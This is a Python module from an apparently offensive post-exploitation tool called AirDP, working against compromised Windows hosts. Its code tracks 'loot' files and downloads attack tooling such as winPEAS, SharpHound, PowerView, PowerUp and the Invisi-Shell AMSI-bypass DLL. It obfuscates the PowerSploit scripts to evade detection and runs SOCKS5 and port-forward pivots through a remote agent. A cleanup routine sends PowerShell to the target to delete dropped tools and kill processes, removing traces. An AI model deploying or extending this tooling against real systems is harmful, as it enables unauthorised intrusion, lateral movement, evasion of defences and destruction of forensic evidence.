import os
import shutil
import socket
import struct
import subprocess
import sys
import threading
import time
from pathlib import Path

from .agent import AgentClient
from .util import BASE, PROJECT_DIR, pid_alive, ps_quote as _ps_quote, read_json, session_dir, write_json_atomic


def loot_files(max_depth=3):
    d = BASE / "loot"
    if not d.is_dir():
        return []
    files = []
    for f in d.rglob("*"):
        if not f.is_file():
            continue
        try:
            rel = f.relative_to(d)
            if len(rel.parts) > max_depth:
                continue
        except ValueError:
            continue
        files.append(f)
    files.sort(key=lambda x: x.stat().st_mtime, reverse=True)
    return files


def modules_info():
    tools = PROJECT_DIR / "tools"
    items = [
        ("agent ligolo", tools / "agent.exe"),
        ("airdp-agentd", tools / "airdp-agentd.exe"),
        ("airdp-native", tools / "airdp-native.exe"),
        ("airdp-relay", tools / "airdp-relay.exe"),
        ("InvisiShellProfiler", tools / "InvisiShellProfiler.dll"),
        ("PowerView", tools / "modules" / "PowerView.ps1"),
        ("PowerUp", tools / "modules" / "PowerUp.ps1"),
        ("winPEAS", tools / "winpeas.exe"),
        ("SharpHound zip", tools / "sharphound.zip"),
        ("SharpHound mem zip", tools / "sharphound-mem.zip"),
        ("winPEAS mem zip", tools / "winpeas-mem.zip"),
        ("Seatbelt mem zip", tools / "seatbelt-mem.zip"),
    ]
    rows = []
    for name, p in items:
        try:
            sz = p.stat().st_size
        except OSError:
            sz = 0
        if sz > 0:
            rows.append((name, str(p), sz, True))
        else:
            rows.append((name, str(p), 0, False))
    return rows


def portfwd_file(target):
    return session_dir(target) / "portfwd.json"


def _load_portfwd(target):
    data = read_json(portfwd_file(target), []) or []
    if not isinstance(data, list):
        return []
    out = []
    for e in data:
        if pid_alive(e.get("pid")):
            out.append(e)
    return out


def _cleanup_portfwd(target):
    out = _load_portfwd(target)
    write_json_atomic(portfwd_file(target), out)
    return out


def _pipe_tunnel(conn, tun):
    def local_to_tunnel():
        try:
            while True:
                data = conn.recv(65536)
                if not data:
                    break
                tun.sendall(data)
        except Exception:
            pass
        finally:
            try:
                tun.close(wait=False)
            except Exception:
                pass

    t = threading.Thread(target=local_to_tunnel, daemon=True)
    t.start()
    try:
        while True:
            data = tun.recv()
            if not data:
                break
            conn.sendall(data)
    except Exception:
        pass
    finally:
        try:
            conn.close()
        except Exception:
            pass
        try:
            tun.close(wait=False)
        except Exception:
            pass


def run_portfwd(target, lport, dest_host, dest_port, host="127.0.0.1"):
    from . import tunnel
    from .agent import AgentClient

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((host, int(lport)))
    srv.listen(64)

    def handle(conn):
        tun = None
        try:
            client = AgentClient(target)
            tun = tunnel.open_tcp(client, dest_host, int(dest_port), timeout=15.0)
        except Exception:
            try:
                conn.close()
            except Exception:
                pass
            if tun is not None:
                try:
                    tun.close(wait=False)
                except Exception:
                    pass
            return
        _pipe_tunnel(conn, tun)

    try:
        while True:
            c, _ = srv.accept()
            threading.Thread(target=handle, args=(c,), daemon=True).start()
    finally:
        try:
            srv.close()
        except Exception:
            pass


def start_portfwd(target, lport, dest):
    lport = int(lport)
    if ":" not in dest:
        raise RuntimeError("destination must be host:port")
    dest_host, dest_port_s = dest.rsplit(":", 1)
    dest_host = dest_host.strip("[]")
    try:
        dest_port = int(dest_port_s)
    except Exception:
        raise RuntimeError("destination port must be numeric")
    if not dest_host or dest_port <= 0 or dest_port > 65535:
        raise RuntimeError("invalid destination")
    entries = _cleanup_portfwd(target)
    for e in entries:
        if e.get("lport") == lport:
            raise RuntimeError(f"port {lport} already forwarded (pid={e.get('pid')})")
    _check_port_free("127.0.0.1", lport)
    p = subprocess.Popen(
        [sys.executable, str(PROJECT_DIR / "airdp"), "_portfwd", target, str(lport), dest_host, str(dest_port)],
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        start_new_session=True,
    )
    time.sleep(0.3)
    if p.poll() is not None:
        raise RuntimeError("portfwd daemon exited immediately")
    entries.append({"lport": lport, "dest": f"{dest_host}:{dest_port}", "pid": p.pid, "started": time.time()})
    write_json_atomic(portfwd_file(target), entries)
    return entries[-1]


def stop_portfwd(target, lport):
    entries = _load_portfwd(target)
    keep = []
    stopped = False
    for e in entries:
        try:
            matches = int(e.get("lport")) == int(lport)
        except Exception:
            matches = False
        if matches:
            pid = e.get("pid")
            if pid and pid_alive(pid):
                try:
                    os.killpg(int(pid), 15)
                except Exception:
                    try:
                        os.kill(int(pid), 15)
                    except Exception:
                        pass
            stopped = True
        else:
            keep.append(e)
    write_json_atomic(portfwd_file(target), keep)
    return stopped


def stop_all_portfwd(target):
    for e in _cleanup_portfwd(target):
        pid = e.get("pid")
        if pid and pid_alive(pid):
            try:
                os.killpg(int(pid), 15)
            except Exception:
                try:
                    os.kill(int(pid), 15)
                except Exception:
                    pass
    write_json_atomic(portfwd_file(target), [])


def route_list():
    r = subprocess.run(["ip", "route", "show"], capture_output=True, text=True)
    return r.stdout.strip()


def route_add(cidr, dev="airdp"):
    r = subprocess.run(["sudo", "ip", "route", "add", cidr, "dev", dev])
    return r.returncode


def route_del(cidr, dev="airdp"):
    r = subprocess.run(["sudo", "ip", "route", "del", cidr, "dev", dev])
    return r.returncode


def clean_windows(target, clean_all=False):
    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows agent is not responding")
    cmd = (
        "$tmp = $env:TEMP; "
        "foreach ($n in @('winpeas.exe','sharphound.zip','winpeas-mem.zip','sharphound-mem.zip','seatbelt-mem.zip','InvisiShellProfiler.dll')) { "
        "Remove-Item -LiteralPath (Join-Path $tmp $n) -Force -ErrorAction SilentlyContinue }; "
        "foreach ($p in @('sharphound','airdp_sharphound','airdp_bh_*','airdp_mem_*','airdp_peas_*')) { "
        "Remove-Item -Path (Join-Path $tmp $p) -Recurse -Force -ErrorAction SilentlyContinue }; "
        "Get-ChildItem -LiteralPath $tmp -Filter 'airdp_*run.bat' -ErrorAction SilentlyContinue | Remove-Item -Force -ErrorAction SilentlyContinue; "
        "Get-ChildItem -LiteralPath $tmp -Filter 'airdp_exec_*.txt' -ErrorAction SilentlyContinue | Remove-Item -Force -ErrorAction SilentlyContinue; "
        "Get-ChildItem -LiteralPath $tmp -Filter 'airdp_helper_*' -ErrorAction SilentlyContinue | Remove-Item -Force -ErrorAction SilentlyContinue; "
        "Get-ChildItem -LiteralPath $tmp -Filter 'airdp_*.dat' -ErrorAction SilentlyContinue | Remove-Item -Force -ErrorAction SilentlyContinue; "
    )
    if clean_all:
        stage_path = "%TEMP%\\airdp"
        try:
            stf = session_dir(target) / "share" / "stage.txt"
            if stf.exists():
                stage_path = stf.read_text(errors="replace").strip() or stage_path
        except Exception:
            pass
        qstage = _ps_quote(stage_path)
        cmd += (
            "Get-Process -Name airdp-agent,airdp-agentd,airdp-relay -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue; "
            "Start-Sleep -Milliseconds 150; "
            "$stg = [Environment]::ExpandEnvironmentVariables(" + qstage + "); "
            "Remove-Item -LiteralPath $stg -Recurse -Force -ErrorAction SilentlyContinue; "
            "Remove-Item -Path (Join-Path $tmp 'airdp') -Recurse -Force -ErrorAction SilentlyContinue; "
            "Remove-Item -LiteralPath (Join-Path $tmp 'airdp-agent.exe') -Force -ErrorAction SilentlyContinue; "
            "Remove-Item -LiteralPath (Join-Path $tmp 'airdp-agentd.exe') -Force -ErrorAction SilentlyContinue; "
            "Remove-Item -LiteralPath (Join-Path $tmp 'airdp-native.exe') -Force -ErrorAction SilentlyContinue; "
            "Remove-Item -LiteralPath (Join-Path $tmp 'airdp-psworker.ps1') -Force -ErrorAction SilentlyContinue; "
            "Remove-Item -LiteralPath (Join-Path $tmp 'airdp-relay.exe') -Force -ErrorAction SilentlyContinue; "
            "Get-ChildItem -LiteralPath $tmp -Filter 'airdp_*' -ErrorAction SilentlyContinue | Remove-Item -Recurse -Force -ErrorAction SilentlyContinue; "
        )
    cmd += (
        "Get-Process -Name msedge,MicrosoftEdge,msedgewebview2,iexplore,ServerManager "
        "-ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue; "
        "Write-Output 'CLEAN_OK'"
    )
    resp = client.exec(cmd, timeout=60.0)
    if not resp.get("ok"):
        raise RuntimeError(resp.get("err") or "clean failed")
    try:
        from .rdp import clean_edge_via_agent

        clean_edge_via_agent(client)
    except Exception:
        pass


def update_modules():
    import zipfile
    import tempfile

    tools = PROJECT_DIR / "tools"
    tools.mkdir(parents=True, exist_ok=True)
    (tools / "modules").mkdir(parents=True, exist_ok=True)
    results = []

    def _sha256(path):
        import hashlib

        h = hashlib.sha256()
        with open(path, "rb") as f:
            for chunk in iter(lambda: f.read(1024 * 1024), b""):
                h.update(chunk)
        return h.hexdigest()

    def dl(url, dest, min_size=1024, name=""):
        from .playbook import _download
        env_key = "AIRDP_SHA256_" + (name or dest.name).upper().replace("-", "_").replace(".", "_")
        dest_key = "AIRDP_SHA256_" + dest.name.upper().replace("-", "_").replace(".", "_")
        expected = (os.environ.get(env_key) or os.environ.get(dest_key) or "").strip().lower()
        _download(url, dest, min_size=min_size, sha256=expected)
        if expected:
            actual = _sha256(dest)
            if actual != expected:
                try:
                    dest.unlink()
                except Exception:
                    pass
                raise RuntimeError(f"sha256 mismatch for {name or dest.name}: {actual} != {expected}")

    items = [
        ("winpeas", "https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEASx64.exe", tools / "winpeas.exe"),
        ("sharphound", "https://github.com/BloodHoundAD/SharpHound/releases/download/v1.1.1/SharpHound-v1.1.1.zip", tools / "sharphound.zip"),
        ("InvisiShellProfiler", "https://raw.githubusercontent.com/OmerYa/Invisi-Shell/master/build/x64/Release/InvisiShellProfiler.dll", tools / "InvisiShellProfiler.dll"),
        ("PowerView", "https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1", tools / "modules" / "PowerView.ps1"),
        ("PowerUp", "https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Privesc/PowerUp.ps1", tools / "modules" / "PowerUp.ps1"),
    ]
    for name, url, dest in items:
        try:
            dl(url, dest, min_size=1024, name=name)
            results.append((name, True, f"{dest.stat().st_size} octets"))
        except Exception as e:
            results.append((name, False, str(e)))
    tmp = None
    try:
        tmp = Path(tempfile.mkdtemp(prefix="airdp-agentdl-"))
        z = tmp / "agent.zip"
        dl("https://github.com/nicocha30/ligolo-ng/releases/download/v0.9.2/ligolo-ng_agent_0.9.2_windows_amd64.zip", z, min_size=1024, name="ligolo-agent")
        with zipfile.ZipFile(z) as zf:
            extracted = False
            for n in zf.namelist():
                if n.lower().endswith("agent.exe"):
                    with zf.open(n) as src, open(tools / "agent.exe", "wb") as dst:
                        shutil.copyfileobj(src, dst)
                    extracted = True
        if not extracted or not (tools / "agent.exe").is_file() or (tools / "agent.exe").stat().st_size < 1024:
            raise RuntimeError("ligolo agent.exe absent ou invalide dans l'archive")
        results.append(("ligolo-agent", True, f"{(tools / 'agent.exe').stat().st_size} octets"))
    except Exception as e:
        results.append(("ligolo-agent", False, str(e)))
    finally:
        if tmp is not None:
            shutil.rmtree(tmp, ignore_errors=True)
    if shutil.which("go"):
        try:
            r = subprocess.run(
                ["go", "build", "-o", str(tools / "airdp-relay.exe"), "./relay/airdp-relay.go"],
                cwd=str(PROJECT_DIR),
                env={**os.environ, "GOOS": "windows", "GOARCH": "amd64"},
                capture_output=True,
                text=True,
                timeout=120,
            )
            results.append(("airdp-relay", r.returncode == 0, "rebuild go" if r.returncode == 0 else r.stderr[-200:]))
        except Exception as e:
            results.append(("airdp-relay", False, str(e)))
        try:
            r = subprocess.run(
                ["go", "build", "-o", str(tools / "airdp-agentd.exe"), "./relay/agentd"],
                cwd=str(PROJECT_DIR),
                env={**os.environ, "GOOS": "windows", "GOARCH": "amd64"},
                capture_output=True,
                text=True,
                timeout=120,
            )
            results.append(("airdp-agentd", r.returncode == 0, "rebuild go" if r.returncode == 0 else r.stderr[-200:]))
        except Exception as e:
            results.append(("airdp-agentd", False, str(e)))
        try:
            r = subprocess.run(
                ["go", "build", "-o", str(tools / "airdp-native.exe"), "./relay/nativeworker"],
                cwd=str(PROJECT_DIR),
                env={**os.environ, "GOOS": "windows", "GOARCH": "amd64"},
                capture_output=True,
                text=True,
                timeout=120,
            )
            results.append(("airdp-native", r.returncode == 0, "rebuild go" if r.returncode == 0 else r.stderr[-200:]))
        except Exception as e:
            results.append(("airdp-native", False, str(e)))
    try:
        from .rdp import _write_gz_deterministic

        for name in ("airdp-agentd.exe", "airdp-native.exe"):
            src = tools / name
            if src.is_file():
                _write_gz_deterministic(src, src.with_name(name + ".gz"))
    except Exception:
        pass
    try:
        from .obfuscate import write_obfuscated_gz

        for name in ("PowerView.ps1", "PowerUp.ps1"):
            src = tools / "modules" / name
            if src.is_file():
                try:
                    write_obfuscated_gz(src, src.with_name(name + ".gz"))
                except Exception:
                    pass
    except Exception:
        pass
    try:
        from . import security

        security.generate_manifest()
    except Exception:
        pass
    return results


def socks_pid_file(target):
    return session_dir(target) / "socks5.pid"


def _recv_exact(conn, n):
    data = bytearray()
    while len(data) < n:
        try:
            chunk = conn.recv(n - len(data))
        except Exception:
            break
        if not chunk:
            break
        data.extend(chunk)
    return bytes(data)


def run_socks5(target, port=1080, host="127.0.0.1"):
    from . import tunnel
    from .agent import AgentClient

    pf = socks_pid_file(target)
    pf.parent.mkdir(parents=True, exist_ok=True)
    pf.write_text(str(os.getpid()), encoding="utf-8")

    def handle(conn):
        tun = None
        try:
            conn.settimeout(30.0)
            hdr = _recv_exact(conn, 2)
            if len(hdr) < 2 or hdr[0] != 5:
                conn.close()
                return
            nm = hdr[1]
            _methods = _recv_exact(conn, nm) if nm else b""
            if len(_methods) < nm:
                conn.close()
                return
            conn.sendall(b"\x05\x00")
            req = _recv_exact(conn, 4)
            if len(req) < 4 or req[0] != 5 or req[1] != 1:
                conn.sendall(b"\x05\x07\x00\x01\x00\x00\x00\x00\x00\x00")
                conn.close()
                return
            atyp = req[3]
            if atyp == 1:
                raw = _recv_exact(conn, 4)
                if len(raw) < 4:
                    conn.close()
                    return
                addr = socket.inet_ntoa(raw)
            elif atyp == 3:
                ln = _recv_exact(conn, 1)
                if not ln:
                    conn.close()
                    return
                raw = _recv_exact(conn, ln[0])
                if len(raw) < ln[0]:
                    conn.close()
                    return
                addr = raw.decode(errors="replace")
            elif atyp == 4:
                raw = _recv_exact(conn, 16)
                if len(raw) < 16:
                    conn.close()
                    return
                addr = socket.inet_ntop(socket.AF_INET6, raw)
            else:
                conn.close()
                return
            port_bytes = _recv_exact(conn, 2)
            if len(port_bytes) < 2:
                conn.close()
                return
            rport = struct.unpack("!H", port_bytes)[0]
            try:
                tun = tunnel.open_tcp(AgentClient(target), addr, rport, timeout=15.0)
            except Exception:
                conn.sendall(b"\x05\x05\x00\x01\x00\x00\x00\x00\x00\x00")
                conn.close()
                return
            conn.sendall(b"\x05\x00\x00\x01\x00\x00\x00\x00\x00\x00")
            conn.settimeout(None)
            _pipe_tunnel(conn, tun)
        except Exception:
            pass
        finally:
            try:
                conn.close()
            except Exception:
                pass
            if tun is not None:
                try:
                    tun.close(wait=False)
                except Exception:
                    pass

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((host, int(port)))
    srv.listen(64)
    try:
        while True:
            c, _ = srv.accept()
            threading.Thread(target=handle, args=(c,), daemon=True).start()
    finally:
        try:
            if pf.read_text().strip() == str(os.getpid()):
                pf.unlink()
        except Exception:
            pass


def _check_port_free(host, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.bind((host, port))
    except OSError as e:
        raise RuntimeError(f"port {port} déjà utilisé: {e}")
    finally:
        s.close()


def start_socks5(target, port=1080):
    pf = socks_pid_file(target)
    try:
        if pf.exists() and pid_alive(int(pf.read_text().strip())):
            return int(pf.read_text().strip())
    except Exception:
        pass
    _check_port_free("127.0.0.1", port)
    p = subprocess.Popen(
        [sys.executable, str(PROJECT_DIR / "airdp"), "_socksd", target, str(port)],
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        start_new_session=True,
    )
    time.sleep(0.3)
    if p.poll() is not None:
        raise RuntimeError("SOCKS5 server failed to start (vérifiez les logs)")
    return p.pid


def stop_socks5(target):
    pf = socks_pid_file(target)
    try:
        pid = int(pf.read_text().strip())
        if pid_alive(pid):
            try:
                os.killpg(pid, 15)
            except Exception:
                try:
                    os.kill(pid, 15)
                except Exception:
                    pass
    except Exception:
        pass
    try:
        pf.unlink()
    except Exception:
        pass


def doctor(target=None):
    from .util import parse_target

    print("=== AirDP doctor ===")
    # Dépendances Python
    try:
        import cryptography
        print(f"[OK] cryptography: {cryptography.__version__}")
    except ImportError:
        print("[FAIL] cryptography: absent (pip install cryptography)")
    for mod, label in [
        ("prompt_toolkit", "prompt_toolkit (complétion/historique)"),
        ("pexpect", "pexpect (pivot ligolo)"),
        ("impacket", "impacket (transferts SMB)"),
    ]:
        try:
            m = __import__(mod)
            v = getattr(m, "__version__", getattr(m, "version", "?"))
            print(f"[OK] {label}: {v}")
        except ImportError:
            print(f"[WARN] {label}: absent (pip install {mod})")
    for name, binname in [
        ("xfreerdp", os.environ.get("AIRDP_FREERDP") or shutil.which("xfreerdp3") or shutil.which("xfreerdp")),
        ("nxc", shutil.which("nxc") or shutil.which("netexec")),
        ("Xvfb", shutil.which("Xvfb")),
        ("xdotool", shutil.which("xdotool")),
        ("xclip", shutil.which("xclip")),
        ("import", shutil.which("import")),
        ("socat", shutil.which("socat")),
    ]:
        print(f"[{'OK' if binname else 'WARN'}] {name}: {binname or 'absent'}")
    print(f"[{'OK' if os.geteuid() == 0 else 'INFO'}] uid={os.geteuid()}")
    for name, path, size, ok in modules_info():
        print(f"[{'OK' if ok else 'WARN'}] {name}: {path}" + (f" ({size} octets)" if ok else " manquant"))
    try:
        tun = subprocess.run(["ip", "-br", "addr", "show", "tun0"], capture_output=True, text=True)
        print(f"[{'OK' if tun.returncode == 0 and tun.stdout.strip() else 'WARN'}] VPN tun0: {tun.stdout.strip() or 'absent'}")
    except Exception as e:
        print(f"[WARN] VPN tun0: {e}")
    if target:
        s = None
        try:
            info = parse_target(target)
            s = socket.socket()
            s.settimeout(2)
            s.connect((info["host"], info["port"]))
            print(f"[OK] TCP {info['host']}:{info['port']} joignable")
        except Exception as e:
            print(f"[WARN] TCP cible: {e}")
        finally:
            try:
                if s:
                    s.close()
            except Exception:
                pass
        try:
            from .cli import _print_status

            _print_status(target)
        except Exception as e:
            print(f"[WARN] statut session: {e}")

def journal_plain_file(target):
    return session_dir(target) / "journal.jsonl"


def journal_enc_file(target):
    return session_dir(target) / "journal.enc.json"


def encrypt_journal(target, password=None, delete_plain=False):
    from . import vault as vaultmod

    plain = journal_plain_file(target)
    if not plain.exists():
        return False, 0, journal_enc_file(target)
    data = plain.read_bytes()
    blob = vaultmod.encrypt_blob(data, password=password)
    enc = journal_enc_file(target)
    write_json_atomic(enc, blob, mode=0o600)
    if delete_plain:
        try:
            plain.unlink()
        except Exception:
            pass
    return True, len(data), enc


def decrypt_journal_text(target, password=None):
    from . import vault as vaultmod

    enc = journal_enc_file(target)
    if not enc.exists():
        return None
    blob = read_json(enc, {}) or {}
    raw = vaultmod.decrypt_blob(blob, password=password)
    return raw.decode("utf-8", "replace")

